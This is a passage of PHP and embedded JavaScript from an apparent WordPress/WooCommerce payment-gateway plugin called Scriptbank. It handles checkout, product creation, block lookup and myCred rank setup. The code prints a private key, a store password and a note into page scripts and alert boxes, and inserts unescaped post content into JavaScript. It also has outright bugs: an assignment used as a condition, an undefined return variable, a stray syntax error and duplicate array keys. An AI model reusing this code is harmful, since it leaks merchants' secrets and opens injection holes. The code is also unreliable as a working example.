											p.innerText = "Transaction Completed!!!";
											setTimeout( function(){
												divvy.style.display = 'none';
											}, 3000 );
										}
										else {
											p.innerText = "Transaction Incomplete...Please Try Again Later";
											setTimeout( function(){
												divvy.style.display = 'none';
											}, 3000 );
										}
									}, 3000);
								});									
							}, 5000);			
						}
						if(localStorage.checkPass && localStorage.checkNote){
							if( sessionStorage.currentNote ){
								localStorage.lastNote = sessionStorage.currentNote;
								//delete sessionStorage.currentNote;
								delete localStorage.checkPass;
								delete localStorage.checkNote;
							}
							Scriptbill.constructor( '', '', localStorage.checkPass, localStorage.checkNote );
						}
						
						setTimeout( async ()=>{
							if( ! sessionStorage.currentNote && ! localStorage.lastNote ){
								alert("Payment Failed, no Scriptbank Note was Logged In!");
								return;
							} else if( localStorage.lastNote && ! sessionStorage.currentNote ) {
								let conf = confirm("The note you attempted to login did not login successfully. Please check the Password or continue with your logged in note. Do you wish to continue?");
								
								if( conf ){
									sessionStorage.currentNote = localStorage.lastNote;
								} else {
									return;
								}
								
							}
							
							Scriptbill.setPrivateKey('<?php echo $privKey; ?>');
							productID = await Scriptbill.getPublicKey();
							Scriptbill.productID = productID;
							
							alert("setting Private Key: " + '<?php echo $privKey; ?>');
							
							if( Scriptbill.transType )
								Scriptbill.transType = "";
							
							
							let productBlock 	= await Scriptbill.getTransBlock();
							console.log( "productBlock: " + productBlock, "stringifed: " + JSON.stringify( productBlock ) );
									
							if( ! productBlock || productBlock.length < 1 ) {							
								
								alert("No product block...creating product");
								Scriptbill.productConfig.name 			= '<?php echo $name; ?>';
								Scriptbill.productConfig.value 			= '<?php echo $value; ?>';
								Scriptbill.productConfig.units 			= <?php echo $units; ?>;
								Scriptbill.productConfig.description 	= '<?php echo str_replace( "'", "\\'", $description ); ?>';
								Scriptbill.productConfig.images 		= '<?php echo implode(',', $images ); ?>';
								Scriptbill.productKey 					= '<?php echo $privKey; ?>';
								Scriptbill.pass							= '<?php echo $storeKey; ?>';
								let user_pass							= sessionStorage.user_pass;
								sessionStorage.user_pass				= Scriptbill.pass;
								//current user note
								let currentNote							= sessionStorage.currentNote;
								sessionStorage.currentNote				= '<?php echo $storeNote; ?>';
								Scriptbill.create_product().then( block =>{
									sessionStorage.currentNote				= currentNote;
									sessionStorage.user_pass				= user_pass;						
									if( block ) {
										alert( "Created Product, new block inspect: " + block.transType );
										processTransaction( block );
									}	
									else 
										alert("Creating Product Failed!!!");
									
									
																
								})
							} else {
								alert("Not Creating Product!!!");
								if( productBlock.length )
									productBlock 		= await Scriptbill.getCurrentBlock( productBlock );
							
								processTransaction( productBlock );							
							}
						}, 2000);		
								
							
							
							
								
						</script>
					<?php
				}
			endforeach;
			
		}
		
		public function scriptbank_gateway_class( $methods ){
			 $methods[] = 'WC_Scriptbill_Gateway'; 
			return $methods;
		}
		
		public function process_scriptbank_payment(){
			
			//var_dump( $_GET );
			
			//scriptbank payment will only process if we choose the payment method.
			if($_GET['payment_method'] != 'scriptbank_payment')
				return;
		}
		
		public function scriptbank_payment_update_order_meta( $order_id ) {

			if($_GET['payment_method'] != 'custom')
				return;

			// echo "<pre>";
			// print_r($_GET);
			// echo "</pre>";
			// exit();

			update_post_meta( $order_id, 'mobile', $_GET['mobile'] );
			update_post_meta( $order_id, 'transaction', $_GET['transaction'] );
		}
		
		public function scriptbank_checkout_field_display_admin_order_meta( $order ){
			$method = get_post_meta( $order->id, '_payment_method', true );
			if($method != 'scriptbank')
				return;

			$mobile = get_post_meta( $order->id, 'mobile', true );
			$transaction = get_post_meta( $order->id, 'transaction', true );

			echo '<p><strong>'.__( 'Mobile Number', 'scriptbank' ).':</strong> ' . $mobile . '</p>';
			echo '<p><strong>'.__( 'Transaction ID', 'scriptbank').':</strong> ' . $transaction . '</p>';
		}
		

		
		public function add_scriptbank_currency_symbol( $symbol, $currency ){
			
			global $site_types;
			
			switch( $currency ){
				case "Scriptbank Credit" :
					$symbol = "SB$";
				break;
			}
			
			if( ! is_null( $site_types ) && in_array( $currency, $site_types ) ){
				$symbol 		= array_search( $currency, $site_types );
			}
			
			return $symbol;
		}
		
		public function add_scriptbank_currency( $currency ){
			global $site_types;
			
			$file = ABSPATH . "currency.txt";
			
			if( ! file_exists( $file ) )
				touch( $file );
			
			file_put_contents( $file, json_encode( $currency ) );
			
			$currency['SBCRD']	= __('Scriptbank Cryptonote', 'scriptbank');
			
			if( ! is_null( $site_types ) ){
				foreach( $site_types as $type ){
					$currency[ $type ]	= $type . __( "Credit", 'scriptbank' );
				}
			}
			
			return $currency;
		}
		
		public function add_wallet_id_to_username( $username ){
			
			$_GLOBALS['var_name'] = 'value';//code blocks functions logics switch loops error handling
			
			//for, foreach, while, do while, filter, mapping
			
			if( isset( $_POST['user_wallet'] ) ){
				$wallet = esc_attr( $_POST['user_wallet'] );
				return $walletID;
			}
			
			return $username;
			
		}
		
		public function get_site_business_manager_id(){
			$businessMID = get_site_option('businessManagerID');
			
			if( is_null( $businessMID ) ){
				//if the business manager user is not yet set, we use the administrator
				$businessMID = 1;
				update_site_option( 'businessManagerID', $businessMID );
			}
			
			return $businessMID;
		}
		
		public function get_blocks( $type = 'latest', $limit = 10, $key = "blockID", $timeLimit = 0 ){
			global $wpdb;
			
			$table =$wpdb->prefix . 'scriptTransactions';
			$curTime = time() * 1000;
			$timeLimit 	= intval( $timeLimit * 1000 );
			
			$query = "SELECT * FROM {$table}";
			
			/* if( $timeLimit && $timeLimit > 1000 && $timeLimit < $curTime ){
				$query .= " WHERE transTime BETWEEN {$curTime} AND {$timeLimit}";
			}
			
			if( $key )
				$query .= " ORDERBY {key} DESC";
			
			$query 	.= " LIMIT {$limit}"; */
			
			/* $results 	= $wpdb->get_results( $wpdb->prepare( $query ) );
			//var_dump( $results );
			return $results; */
			
			$data 		= get_site_option( "scriptbank_block_data" );
				
			if( ! $data || ! $data["map"] || ! is_array( $data["map"] ) ){
				return array();
			}
			
			$serverKey 		= $_GET['serverKey'];
			$user_dir 		= array();
			
			if( $type = 'latest' ){
				$values 	= $data["map"];				
				$keys 		= $values[$key];					
				$results 	= array();
				$count 		= 1;
				
				
				if( isset( $serverKey ) && $count < $limit ){
					$user_dir 		= (array) get_site_option( $serverKey );
					$values 		= $user_dir["map"];
					
					if( is_array( $values[$key] ) ){
						$keys 			= $values[$key];
						$reverse_keys 	= array_reverse( $keys );
						
						if( ! $timeLimit )
							$timeLimit 	= strtotime("1 days ago") * 1000;
						
						foreach( $reverse_keys as $key ){
							$indexes 	= array_keys( $keys, $key );
							foreach( $indexes as $index ){
								$transTimes = $values['transTime'];
								$blockIDs 	= $values['blockID'];
								$transTime 	= $transTimes[$index];
								$blockID 	= $blockIDs[$index];
								$block 		= get_site_option( $blockID );
								
								if( $count <= $limit && $blockID && $transTime && $transTime > $timeLimit && $block ){
									array_push( $results, $block );
									break;
								}							
							}
							
							if( $count > $limit ) break;						
							$count++;
						}
					}
				}
				
				
				if( is_array( $keys ) ){					
					$reverse_keys = array_reverse( $keys );
					
					if( ! $timeLimit )
						$timeLimit 	= strtotime("1 days ago") * 1000;
					
					foreach( $reverse_keys as $key ){
						$indexes 	= array_keys( $keys, $key );
						foreach( $indexes as $index ){
							$transTimes = $values['transTime'];
							$blockIDs 	= $values['blockID'];
							$transTime 	= $transTimes[$index];
							$blockID 	= $blockIDs[$index];
							$block 		= get_site_option( $blockID );
							
							if( $count <= $limit && $blockID && $transTime && $transTime > $timeLimit && $block ){
								array_push( $results, $block );
								break;
							}							
						}
						
						if( $count > $limit ) break;						
						$count++;
					}
				}

				
				
				return $results;
			}
			else if( strpos( $type, 'seconds' ) || strpos( $type, 'minutes' ) || strpos( $type, 'hours' ) || strpos( $type, 'days' ) || strpos( $type, 'weeks' ) || strpos( $type, 'months' ) || strpos( $type, 'years' ) ) {
				$transTime = strtotime( $type . ' ago' );				
				$keys 		= $data['transTime'];
				$results 	= array();
					
				if( is_array( $keys ) ){
					$filtered 	= array_filter( function( $key ){
						if( $transTime <= $key ) return $key;
					}, $keys );
					
					foreach( $filtered as $key => $filter ){
						$blockID 	= $data['blockID'][$key];
						array_push( $results, $data[$blockID] );
					}
				}
				
				
				return $results;
			}
			
		}
		
		public function add_scriptbank_ranks(){
			
			if( ! defined( 'MYCRED_DEFAULT_TYPE_KEY' ) ) return;
			
			//rank types include Business Ranks, Business Manager Ranks, Military Ranks, Political Ranks, Fellowship Ranks, Investor Ranks
			
			$scriptbank_ranks = array(
				"Level 1" 	=> array( "CMBF Beginner"/*Fellowship Rank*/, "CMBF Recruit"/*Military Rank*/, "CMBF Apprentice"/*Business Rank*/, "CMBF Trainee"/*Business Manager Rank*/, "CMBF Council Member"/*Political Rank*/, "CMBF Asset Seeker"/*Investment Rank*/),
				"Level 2" 	=> array("CMBF Member", "CMBF Recruit Two", "CMBF Apprentice Two", "CMBF Executive Trainee", "CMBF Council Member Two", "CMBF Asset Taker"),				
				"Level 3"	=> array( "CMBF Trainee Worker", "CMBF Private", "CMBF Establisher", "CMBF Officer", "CMBF Councilor", "CMBF Asset Bringer" ),
				"Level 4"	=> array( "CMBF Worker", "CMBF Private Two", "CMBF Proprietor", "CMBF Assistant Business Officer", "CMBF Senior Councilor", "CMBF Asset Owner"),
				"Level 5"	=> array( "CMBF Senior Worker", "CMBF Private Second Class", "CMBF Senior Proprietor", "CMBF Assistant Senior Business Officer", "CMBF Local Councilor", "CMBF Asset Raiser" ),
				"Level 5" 	=> array( "CMBF Assistant Deacon", "CMBF Private First Class", "CMBF Executive Proprietor", "CMBF Business Officer", "CMBF Area Councilor", "CMBF Asset Multiplier" ),
				"Level 6"	=> array( "CMBF Deacon", "CMBF Lance Corporal", "CMBF Senior Proprietor", "CMBF Deputy Business Officer",  "CMBF Inspecting Councilor", "CMBF Asset Grader"),
				"Level 7"	=> array("CMBF Senior Deacon", "CMBF Corporal", "CMBF Senior Executive Proprietor", "CMBF Senior Deputy Business Officer", "CMBF Deputy Local Chairman", "CMBF Asset Manager Gold"),
				"Level 8"	=> array("CMBF High Deacon", "CMBF High Corporal", "CMBF Sleeping Business Partner", "CMBF Business Officer", "CMBF Local Chairman Adviser", "CMBF Asset Manager Platinum"),
				"Level 9"	=> array("CMBF Assistant Priest", "CMBF Sergent", "CMBF Assisting Business Partner", "CMBF Deputy Senior Business Officer", "CMBF Local Chairman Cabin Member", "CMBF Asset Manager Diamond"),
				"Level 10"	=> array("CMBF Priest", "CMBF Senior Sergent", "CMBF Acting Business Partner", "CMBF Senior Business Officer", "CMBF Local Chairman", "CMBF Asset Manager Star"),
				"Level 11"	=> array("CMBF High Priest", "CMBF Staff Sergent", "CMBF Business Partner", "CMBF Assistant Business Manager", "CMBF Local Inspector", "CMBF Asset Manager Galaxy"),
				"Level 12"	=> array("CMBF Senior High Priest", "CMBF Warrant Officer", "CMBF Senior Business Partner", "CMBF Acting Business Manager", "CMBF Honourable", "CMBF High Asset Manager Gold"),
				"Level 13"	=> array("CMBF Chief Priest", "CMBF Senior Warrant Officer", "CMBF Business Gold Partner", "CMBF Business Manager", "CMBF Golden Honourable", "CMBF High Asset Manager Platinum"),
				"Level 14"	=> array("CMBF High Chief Priest", "CMBF Deputy Chief Warrant Officer", "CMBF Business Platinum Partner", "CMBF Assistant Local Business Manager", "CMBF Platinum Honourable", "CMBF High Asset Manager Diamond"),
				"Level 15"	=> array("CMBF Assistant Bishop", "CMBF Chief Warrant Officer 1", "CMBF Business Star Partner", "CMBF Local Business Manager", "CMBF Star Honourable", "CMBF High Asset Manager Star"),				
				"Level 16"	=> array("CMBF Area Bishop", "CMBF Chief Warrant Officer 2", "CMBF Business Product Inventor", "CMBF Assistant Area Business Manager", "CMBF House Clerk", "CMBF Senior Asset Manager"),
				"Level 16"	=> array("CMBF Assistant State Bishop", "CMBF Chief Warrant Officer 3", "CMBF Business Golden Product Inventor", "CMBF Area Business Manager", "CMBF Deputy Chief Whip", "CMBF Senior Asset Manager Gold"),//Deputy Lieutenant
				"Level 17"	=> array("CMBF State Bishop", "CMBF Chief Warrant Officer 4", "CMBF Business Platinum Product Inventor", "CMBF Assistant State Business Manager", "CMBF Chief Whip", "CMBF Senior Asset Manager Platinum"),//
				"Level 18"	=> array("CMBF Assistant Regional Bishop", "CMBF Chief Warrant Officer 5", "CMBF Business Diamond Product Inventor", "CMBF State Business Manager", "CMBF Deputy Majority Leader", "CMBF Senior Asset Manager Star"),//
				"Level 19"	=> array("CMBF Regional Bishop", "CMBF Deputy Lieutenant", "CMBF Business Star Product Inventor", "CMBF Assistant Regional Business Manager", "CMBF Majority Leader", "CMBF Asset Director"),//Regional Lieutenant
				"Level 19"	=> array("CMBF Assistant National Bishop", "CMBF Second Lieutenant", "CMBF Business Product Manager", "CMBF Regional Business Manager", "CMBF Deputy Speaker", "CMBF Asset Director Gold"),//
				"Level 20"	=> array("CMBF National Bishop", "CMBF Lieutenant", "CMBF Business Gold Product Manager", "CMBF Assistant National Business Manager", "CMBF House Speaker", "CMBF Asset Director Platinum"),
				"Level 21"	=> array("CMBF ArchBishop", "CMBF State Lieutenant", "CMBF Business Platinum Product Manager", "CMBF National Business Manager", "CMBF Deputy State Governor", "CMBF Asset Director Diamond"),//Captain
				"Level 22"	=> array("CMBF Senior ArchBishop", "CMBF National Lieutenant", "CMBF Business Star Product Manager", "CMBF Assistant Continental Business Manager", "CMBF State Governor", "CMBF Asset Director Star"),//Senior Captain
				"Level 23"	=> array("CMBF Continental ArchBishop", "CMBF Captain", "CMBF Business Product Director", "CMBF Continental Business Manager", "CMBF State Inspector", "CMBF Asset Commander"),
				"Level 24"	=> array("CMBF Senior Continental ArchBishop", "CMBF Senior Captain", "CMBF Business Gold Product Director", "CMBF Assistant General Business Manager", "CMBF Deputy Minister of State", "CMBF Asset Commander"),
				"Level 25"	=> array("CMBF Chief ArchBishop", "CMBF Chief Captain", "CMBF Business Platinum Product Director", "CMBF Assistant General Business Manager", "CMBF Minister of State", "CMBF Asset Commander Gold"),
				"Level 26"	=> array("CMBF Senior ArchBishop", "CMBF Captain Major", "CMBF Business Diamond Product Director", "CMBF Deputy General Business Manager", "CMBF Assistant Regional Minister", "CMBF Asset Commander Platinum"),
				"Level 27"	=> array("CMBF Assistant National Cardinal", "CMBF Major", "CMBF Business Star Product Director", "CMBF General Business Manager", "CMBF Regional Minister", "CMBF Asset Commander Star"),
				"Level 28"	=> array("CMBF National Cardinal", "CMBF Chief Major", "CMBF Business Product Chairman", "CMBF Assistant State Business Director", "CMBF Assistant National Minister", "CMBF Asset Analyst"),
				"Level 28"	=> array("CMBF Assistant Continental Cardinal", "CMBF Lieutenant Colonel", "CMBF Business Gold Product Chairman", "CMBF State Business Director", "CMBF National Minister", "CMBF Gold Asset Analyst"),
				"Level 29"	=> array("CMBF Continental Cardinal", "CMBF Colonel", "CMBF Business Platinum Product Chairman", "CMBF Assistant Regional Business Director", "CMBF National House Member", "CMBF Platinum Asset Analyst"),
				"Level 30"	=> array("CMBF Pope Carbinet Member", "CMBF Colonel Major", "CMBF Business Diamond Product Chairman", "CMBF Regional Business Director", "CMBF National House Leader", "CMBF Diamond Asset Analyst"),
				"Level 31"	=> array("CMBF Pope Carbinet Leader", "CMBF Brigadier General", "CMBF Business Star Product Chairman", "CMBF Assistant National Business Director", "CMBF National House Minority Whip", "CMBF Star Asset Analyst"),
				"Level 32"	=> array("CMBF Pope Carbinet Minority Whip Leader", "CMBF Brigadier General Star 2", "CMBF Business Vice Executive State Product Chairman", "CMBF Deputy National Business Director", "CMBF National House Majority Whip", "CMBF Asset Trader"),
				"Level 33"	=> array("CMBF Pope Carbinet Majority Whip Leader", "CMBF Brigadier General Star 3", "CMBF Business Executive State Product Chairman", "CMBF National Business Director", "CMBF Assistant National House Overseer", "CMBF Gold Asset Trader"),
				"Level 34"	=> array("CMBF Pope Assistant Carbinet Overseer", "CMBF Brigadier General Star 4", "CMBF Business Vice Executive Regional Product Chairman", "CMBF Vice Continental Business Director", "CMBF National House Overseer", "CMBF Platinum Asset Trader"),
				"Level 35"	=> array("CMBF Pope Carbinet Overseer", "CMBF Brigadier General Star 5", "CMBF Business Executive Regional Product Chairman", "CMBF Continental Business Director", "CMBF National House Assistant Counsellor", "CMBF Diamond Asset Trader"),
				"Level 36"	=> array("CMBF Pope Carbinet Assistant Counsellor", "CMBF Major General", "CMBF Business Vice Executive National Product Chairman", "CMBF Vice Principal Business Director", "CMBF National House Counsellor", "CMBF Star Asset Trader"),
				"Level 37"	=> array("CMBF Pope Carbinet Counsellor", "CMBF Major General Star 2", "CMBF Business Executive National Product Chairman", "CMBF Principal Business Director", "CMBF National Minority House Leader", "CMBF Asset Market Leader"),
				"Level 38"	=> array("CMBF Pope Carbinet Minority Leader", "CMBF Major General Star 3", "CMBF Business Vice Executive Continental Product Chairman", "CMBF Principal Gold Business Director", "CMBF National Majority House Leader", "CMBF Gold Asset Market Leader"),
				"Level 39"	=> array("CMBF Pope Carbinet Majority Leader", "CMBF Major General Star 4", "CMBF Business Executive Continental Product Chairman", "CMBF Principal Platinum Business Director", "CMBF National Council House Chair", "CMBF Platinum Asset Market Leader"),
				"Level 40"	=> array("CMBF Pope Carbinet Council Chair", "CMBF Major General Star 5", "CMBF Business Principal", "CMBF Principal Diamond Business Director", "CMBF National House Secretary", "CMBF Star Asset Market Leader"),
				"Level 41"	=> array("CMBF Pope Carbinet Council Secretary", "CMBF Lieutenant General", "CMBF Business Don", "CMBF Principal Star Business Director", "CMBF National House Vice President", "CMBF Asset Holder"),
				"Level 42"	=> array("CMBF Pope Carbinet Vice Chairman", "CMBF Lieutenant General Star 1", "CMBF Business Don King", "CMBF Business Vice Chairman", "CMBF National House President", "CMBF Gold Asset Holder"),
				"Level 43"	=> array("CMBF Pope Carbinet Chairman", "CMBF Lieutenant General Star 2", "CMBF Business Don King 5", "CMBF Business Vice Chairman Advicer", "CMBF National Adviser", "CMBF Platinum Asset Holder"),
				"Level 44"	=> array("CMBF Pope Adviser", "CMBF Lieutenant General Star 3", "CMBF Business Don King 4", "CMBF Special Business Vice Chairman Advicer", "CMBF Special National Adviser", "CMBF Diamond Asset Holder"),
				"Level 45"	=> array("CMBF Pope Special Adviser", "CMBF Lieutenant General Star 4", "CMBF Business Don King 3", "CMBF Business Vice Chairman", "CMBF National Chief of Staff", "CMBF Star Asset Holder"),
				"Level 46"	=> array("CMBF Pope Special Adviser", "CMBF Lieutenant General Star 5", "CMBF Business Don King 2", "CMBF Business Chairman Adviser", "CMBF National Senate Vice President", "CMBF Investor"),
				"Level 47"	=> array("CMBF Assistant Pope", "CMBF General", "CMBF Business Don King 1", "CMBF Special Business Chairman Adviser", "CMBF National Senate President", "CMBF Special Investor"),
				"Level 48"	=> array("CMBF Deputy Pope", "CMBF General Star 2", "CMBF Don Knight", "CMBF Business Chairman Adviser", "CMBF National Vice President", "CMBF Principal Investor"),
				"Level 49"	=> array("CMBF Pope Knight", "CMBF General Star 3", "CMBF High Knight", "CMBF Business Chairman", "CMBF National President", "CMBF Investor General"),
				"Level 50"	=> array("CMBF Pope", "CMBF Commander General", "CMBF Don King 1", "CMBF Business Chairman", "CMBF National President", "CMBF Investor General")				
			);
			$min 		= 0;
			$max 		= 20;
			$level 		= 0;
			$rankType 	= 0;
			$limit 		= 5;//helps save server resource when adding ranks to the 
			//server
			foreach( $scriptbank_ranks as $ranks ){
				$lastLevel = $level;
				$level++;
				
				foreach( $ranks as $rank ){
					$rankType++;
					if( $lastLevel < $level )
						$rankType = 1;
					
					if( $limit == 0 ) break;
					
					if( ! $this->post_exists( $rank ) ){
						$limit--;
						$args = array(
							'post_title' 	=> $rank,
							'post_type'		=> 'mycred_rank',
							'post_status'	=> 'publish',
							'post_name'		=> strtolower( str_replace( ' ', '-', $rank) ),
							'post_author'	=> 1						
						);
						
						$post_id   = wp_insert_post( $args );
						
						if( $post_id ) {
							update_post_meta( $post_id, 'mycred_rank_min', $min );
							update_post_meta( $post_id, 'mycred_rank_max', $max );
							update_post_meta( $post_id, 'ctype', MYCRED_DEFAULT_TYPE_KEY );
							
							//creating the thumbnail for the rank.
							include_once( ABSPATH . 'wp-admin/includes/image.php' );
							$one 	  	= 1;
							//var_dump( $level );
							$add 		= ( $level + $rankType );
							$ranky 		= ( $add - $one);
							
							$ranky 	 	= ( ( $level + $rankType ) - $one);
							$imageurl 	= $this->baseUrl . 'images/ranks/rank' . $ranky . '.png';
							$imagetype = end(explode('/', getimagesize($imageurl)['mime']));
							$uniq_name = date('dmY').''.(int) microtime(true); 
							$filename = $uniq_name.'.'.$imagetype;

							$uploaddir = wp_upload_dir();
							$uploadfile = $uploaddir['path'] . '/' . $filename;
							$contents= file_get_contents($imageurl) or false;
							$savefile = fopen($uploadfile, 'w') or false;

							if( ! $savefile ) continue;
							fwrite($savefile, $contents);
							fclose($savefile);

							$wp_filetype = wp_check_filetype(basename($filename), null );
							$attachment = array(
								'post_mime_type' => $wp_filetype['type'],
								'post_title' => $filename,
								'post_content' => '',
								'post_status' => 'inherit'
							);

							$attach_id = wp_insert_attachment( $attachment, $uploadfile );
							
							if( $attach_id ) {
								$imagenew = get_post( $attach_id );
								$fullsizepath = get_attached_file( $imagenew->ID );
								$attach_data = wp_generate_attachment_metadata( $attach_id, $fullsizepath );
								wp_update_attachment_metadata( $attach_id, $attach_data ); 

								update_post_meta( $post_id, '_thumbnail_id', $attach_id );
							}
						}
					}
				}
				
				$min = $max;
				$max = $max * 5;
			}
		}
		
		public function scriptbank_notices__mycred_error(){
			 ?>
			<div class="notice notice-error is-dismissible">
				<p><?php _e( 'Scriptbank Depends on Mycred to function! Please activate mycred to continue!', 'scriptbank' ); ?></p>
			</div>
			<?php
		}
		
		public function scriptbank_notices__mycred_success(){
			 ?>
			<div class="notice notice-success is-dismissible">
				<p><?php _e( 'Hurray!!! Mycred Installed!! Scriptbank is Successfully Added to this Website!', 'scriptbank' ); ?></p>
			</div>
			<?php
		}
		public function scriptbank_registeration__notices(){
			 ?>
			<div class="notice notice-warning">

				<p><?php echo 'Scriptbank is not yet activated on this website! Register now with the Company Matrix Business Fellowship to get it activated <a href="'.admin_url().'admin.php?page=cmbf-registration.php">here</a>'; ?></p>
			</div>
			<?php
		}
		
		public function credit_exists( $credit_id ){			
			
			$row = $this->get_block( $credit_id, 'noteType' );
			
			if( $row )
				return true;
			
			else 
				return false;
		}
		
		public function add_meta_box( $post_type ){
			
			if( $post_type != 'product' ) return;
			
			add_meta_box(
				'scriptbank_meta_box',
				__( 'Add Product To Scriptbank Credit', 'scriptbank' ),
				array( $this, 'render_meta_box_content' ),
				$post_type,
				'advanced',
				'high'
			);
		}
		
		public function render_meta_box_content( $post ){
			$user = wp_get_current_user();
			// Add an nonce field so we can check for it later.
			wp_nonce_field( 'scriptbank_inner_custom_box', 'scriptbank_inner_custom_box_nonce' );
			
			// Use get_post_meta to retrieve an existing value from the database.
			$value 			= get_post_meta( $post->ID, 'scriptbank_budget_value', true );
			$productItems 	= get_post_meta( $post->ID, 'scriptbank_product_items', true );
			// Display the form, using the current value.
			?>
			<label for="scriptbank_budget" class="script-text">
				<?php _e( 'Set Product Seller', 'scriptbank' ); ?>
			</label>
		
			<input type="text" id="scriptbank_budget" name="scriptbank_budget" placeholder="<?php echo $user->ID . ' - ' . $user->user_login ?>" size="25" oninput="checkUser('scriptbank_budget');" class="script-input"/><br>
				<input type="hidden" id="sellersID" value="<?php echo $user->ID; ?>" name="sellersID" /> 
				<input type="hidden" id="productKey" value="" name="productKey" /> 
				
			<i class="script-text script-small"><?php _e( 'Please set the seller of the product. Leave empty if you are the seller.', 'scriptbank' ); ?></i>
			<script type="text/javascript">
				function checkUser(id){
					let el = document.getElementById(id);
					let seller = document.getElementById("sellersID");
					
					if( el ){
						if( el.value.length > 2 ){
							let value = el.value;
							el.value = "Please Wait...";
							let url = new URL( window.location.href );
							url.search = "";
							url.searchParams.set('ajax_nonce', local.nonce);
							url.searchParams.set('userSearchID', value );
							fetch(url).then( response =>{
								return response.text();
							}).then( result =>{
								console.log( result );
								if( result && typeof result == 'string' && result.indexOf('{') == 0 && result.lastIndexOf('}') == ( result.length - 1 ) ) { 
									result = JSON.parse( result );
									if( result.success ){
										el.value = result.userID + ' - ' + result.userName;
										seller.value = result.userID;
									}
									else if( result.error ){
										el.value = "";
										el.setAttribute("placeholder", "User Not Found!");
									}
									else {
										el.value = "";
										el.setAttribute("placeholder", "User Not Found!");
									}
								}
								else {
									el.value = "";
									el.setAttribute("placeholder", "User Not Found!");
								}
							});
						}
					}
				}
				
				//setting the product Key of the product Dynamically
				
				let yurl 	= new URL(window.location.href);
				yurl.searchParams.get('post');
				<?php $storeID 	= get_the_ID(); ?>
				let storeID 	= '<?php echo $storeID; ?>';
				<?php 
					$storeKey 	= get_post_meta( $storeID, 'scriptbank_key', true );
					
					if( ! $storeKey || empty( $storeKey ) ){
						?>
						setTimeout( async ()=>{
							let scriptKey  = await Scriptbill.generateKey(0, true );
							let keyDoc 		= document.getElementById('productKey');
							keyDoc.value 	= scriptKey;
						}, 10);
						);
						<?php
					} else {
						?>
						let keyDoc 		= document.getElementById('productKey');
						keyDoc.value 	= '<?php echo $storeKey;?>';
						<?php
					
					
					$images 	= get_post_meta( $storeID, 'Scriptbill_product_images' );
					
					/*$image_id 	= $product->image_id;
					$image 		= get_post( $image_id );
					array_push( $images, $image->guid );
					
					 $image_ids 	= $product->gallery_image_ids;
					foreach( $image_ids as $image_id ){
						$image = get_post( $image_id );
						array_push( $images, $image->guid );
					} */
					
					if( get_post_meta( $storeID, '_manage_stock', true ) == 'yes' )
						$productUnit  = get_post_meta( $storeID, '_stock', true );
					
					else 
						$productUnit  = 1;
					?>
					if( Scriptbank && storeID && ! window.location.href.toString().includes('post-new.php') && ! localStorage[ storeID ] ){
						
						setTimeout( async ()=>{
						
							Scriptbill.productKey 	=  '<?php echo $storeKey; ?>';
							if( Scriptbill.productKey ){
								Scriptbill.setPrivateKey( Scriptbill.productKey );
								Scriptbill.productConfig.productID 	= await Scriptbill.getPublicKey();
							}
							Scriptbill.productConfig.name = '<?php echo $post->post_title; ?>';
							Scriptbill.productConfig.value = '<?php echo get_post_meta( $storeID, '_price', true ); ?>';
							Scriptbill.productConfig.units = <?php echo $productUnit; ?>;
							Scriptbill.productConfig.description =  '<?php echo $post->post_content; ?>';
							Scriptbill.productConfig.images = '<?php echo implode( ',', $images ); ?>';
							Scriptbill.create_product().then( block =>{
								if( block.transType == "CREATEPRODUCT" && block.productID ) {
									localStorage[ storeID ] = block.productID;
									alert('Product Created');							
								}
								
								else alert(' Product Not Created' );
							});
						}, 10);
						
					}
		<?php } ?>
			</script>
			<br><br>
			<a id="budget-item-button" class="script-btn"><i class="fa fa-plus"></i>Add Budget Item</a>
			<div id="budget-item-div" style="display:none;"></div>
			<div id="script-modal" class="script-modal">
				<div class="script-modal-content" id="script-content">
					<div class="script-panel">
					<div class="wp-submit script-col">
						<div class="script-col s3 script-left">
						<button name="submit-item" id="submit-item" class="button button-primary" size="20" >Submit</button>
						</div>
						
						<div class="script-col s3 script-right">
						<button name="cancel-item" id="cancel-item" class="button button-secondary script-right" size="20" >Cancel</button>	
						</div>						
					</div>					
				</div><br>
					<div class="script-panel">
					<label for="item-name"><strong class="script-text"><?php _e( 'Item Name','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="text" name="item-name" id="item-name" class="input script-input" value="" size="20" /><br>
						<input type="hidden" name="item-id" id="item-id" value="" size="20" />
						<i class="info"><strong class="script-text"><?php _e( 'The name of the Item you want to purchase in your Budget. Can be any of the product in your store if you want to do a restock!', 'scriptbank' ); ?></strong></i>
					</div>
				</div>
				<div class="script-col">
					<div class="script-panel script-col s5">
						<label for="item-value"><strong class="script-text"><?php _e( 'Item Value', 'scriptbank'); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="item-value" id="item-value" class="input script-input" value="" size="20" /><br>
							<i class="info"><strong class="script-text"><?php _e( 'The Value of the Item you want to purchase','scriptbank' ); ?></strong></i>
						</div>
					</div>								
					<div class="script-panel script-col s5" id="scriptbank-select">
						<label for="scriptbank-address"><strong class="script-text"><?php _e( 'Please enter a Valid Note Address or Product ID of This Merchant.','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="scriptbank-address" id="scriptbank-address" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'The transaction runned by Scriptbank Credit will always be protected by agreements. However, wrong Scriptbank note Address or Product ID of the Merchant may slow down the execution of this budget.','scriptbank' ); ?></strong></i>
						</div>					
					</div>
				</div>
				<div class="script-col">
					<div class="script-panel script-col s5">
						<label for="business-name"><strong class="script-text"><?php _e( 'The Name of the Merchant.','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="business-name" id="business-name" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Name','scriptbank' ); ?></strong></i>
						</div>					
					</div>
					<div class="script-panel script-col s5">
						<label for="business-email"><strong class="script-text"><?php _e( 'The Email of the Merchant.','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="business-email" id="business-email" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Email. This may be required to send sensitive information to the Merchant during fund transfer.','scriptbank' ); ?></strong></i>
						</div>					
					</div>
				</div>
				<div class="script-col">
					<div class="script-panel script-col s5">
						<label for="business-phone"><strong class="script-text"><?php _e( 'The Phone Number of the Merchant.','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
